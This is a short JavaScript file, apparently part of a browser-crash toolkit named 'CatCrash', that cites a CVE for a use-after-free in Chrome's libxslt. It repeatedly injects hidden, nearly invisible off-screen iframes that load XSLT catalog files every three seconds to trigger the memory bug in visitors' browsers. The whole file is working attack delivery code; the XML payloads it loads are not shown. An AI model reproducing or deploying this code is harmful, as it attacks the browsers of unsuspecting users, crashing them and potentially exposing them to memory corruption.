(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    // CVE-2026-125350, chrome libxslt direct pattern cache uaf, chrome < 157.0.8103.50
    function loadXml(dir) {
        CC.try(function () {
            const f = document.createElement('iframe');
            f.src = dir + '/catalog.xml?t=' + Date.now() + '-' + Math.random();
            f.style.cssText = 'position:fixed;left:-2000px;top:0;width:16px;height:16px;border:0;opacity:0.01;';
            document.body.appendChild(f);
            CC._xsltFrames = CC._xsltFrames || [];
            CC._xsltFrames.push(f);
        });
    }

    CC.xsltBomb = function () {
        loadXml('xslt');
        CC.later(400, function () { loadXml('xslt-import'); });

        CC.every(3000, function () {
            loadXml('xslt');
            CC.later(400, function () { loadXml('xslt-import'); });
        });
    };
})();
